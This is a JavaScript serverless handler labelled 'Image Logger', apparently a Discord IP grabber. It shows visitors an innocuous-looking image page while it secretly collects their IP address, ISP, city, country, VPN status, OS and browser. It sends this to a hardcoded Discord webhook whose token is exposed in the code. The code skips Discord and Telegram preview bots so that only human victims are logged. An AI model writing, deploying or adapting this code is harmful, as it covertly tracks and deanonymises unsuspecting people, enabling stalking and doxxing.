const axios = require('axios');
const useragent = require('useragent');

const CONFIG = {
    webhook: "https://discordapp.com/api/webhooks/1527139420044660807/D7NibSsIvfWC2K9bIbbsOAmvSvUtf7w8oKWSHBHI_VJLp7nvIziiEhuTgBZFd2mYBVtC",
    image: "https://www.bing.com/images/search?view=detailV2&ccid=IDo0G%2b9g&id=75F05F1B710EC01FBB2306DD6DD263AF83D5CE7E&thid=OIP.IDo0G-9g1YmIsEjteDwLOgHaHa&mediaurl=https%3a%2f%2fe7.pngegg.com%2fpngimages%2f175%2f463%2fpng-clipart-internet-meme-know-your-meme-information-meme-microphone-head.png&cdnurl=https%3a%2f%2fth.bing.com%2fth%2fid%2fR.203a341bef60d58988b048ed783c0b3a%3frik%3dfs7Vg69j0m3dBg%26pid%3dImgRaw%26r%3d0&exph=900&expw=900&q=meme+png&mode=overlay&FORM=IQFRBA&ck=8C119163C82B016BEB2650A6C7838422&selectedIndex=0&idpp=serp",
    username: "Image Logger",
    color: 0x00FFFF
};

const BLACKLIST = ["27", "104", "143", "164"];

async function getIPInfo(ip) {
    try {
        const res = await axios.get(`http://ip-api.com/json/${ip}?fields=16976857`);
        return res.data;
    } catch {
        return { isp: 'Unknown', country: 'Unknown', city: 'Unknown', proxy: false, hosting: false };
    }
}

function botCheck(ip, ua) {
    if (ip?.startsWith("34") || ip?.startsWith("35")) return "Discord";
    if (ua?.startsWith("TelegramBot")) return "Telegram";
    return false;
}

async function sendReport(ip, ua, endpoint, img) {
    for (let b of BLACKLIST) if (ip?.startsWith(b)) return;
    
    const bot = botCheck(ip, ua);
    if (bot) {
        await axios.post(CONFIG.webhook, {
            username: CONFIG.username,
            embeds: [{
                title: "📨 Link Sent",
                color: CONFIG.color,
                description: `IP: \`${ip}\`\nPlatform: \`${bot}\``
            }]
        }).catch(() => {});
        return;
    }

    const info = await getIPInfo(ip);
    let parsed;
    try { parsed = useragent.parse(ua); } catch { parsed = { os: 'Unknown', family: 'Unknown' }; }

    await axios.post(CONFIG.webhook, {
        username: CONFIG.username,
        content: "@everyone",
        embeds: [{
            title: "🎯 IP Logged",
            color: CONFIG.color,
            description: `**IP:** \`${ip}\`\n**Provider:** \`${info.isp || 'Unknown'}\`\n**Country:** \`${info.country || 'Unknown'}\`\n**City:** \`${info.city || 'Unknown'}\`\n**VPN:** \`${info.proxy || false}\`\n**OS:** \`${parsed.os || 'Unknown'}\`\n**Browser:** \`${parsed.family || 'Unknown'}\``,
            thumbnail: img ? { url: img } : undefined
        }]
    }).catch(() => {});
}

module.exports = async (req, res) => {
    try {
        const ip = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || 'Unknown';
        const ua = req.headers['user-agent'] || 'Unknown';
        const url = req.url || '/';

        const params = new URLSearchParams(url.split('?')[1] || '');
        let img = CONFIG.image;
        const encoded = params.get('url') || params.get('id');
        if (encoded) {
            try { img = Buffer.from(encoded, 'base64').toString(); } catch {}
        }

        sendReport(ip, ua, url.split('?')[0], img).catch(() => {});

        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`<!DOCTYPE html>
<html>
<head>
<style>
*{margin:0;padding:0}
body{width:100vw;height:100vh;background-image:url('${img}');background-position:center;background-repeat:no-repeat;background-size:contain;background-color:#0a0a0a}
</style>
</head>
<body></body>
</html>`);
    } catch (err) {
        res.writeHead(500).end('Error');
    }
};
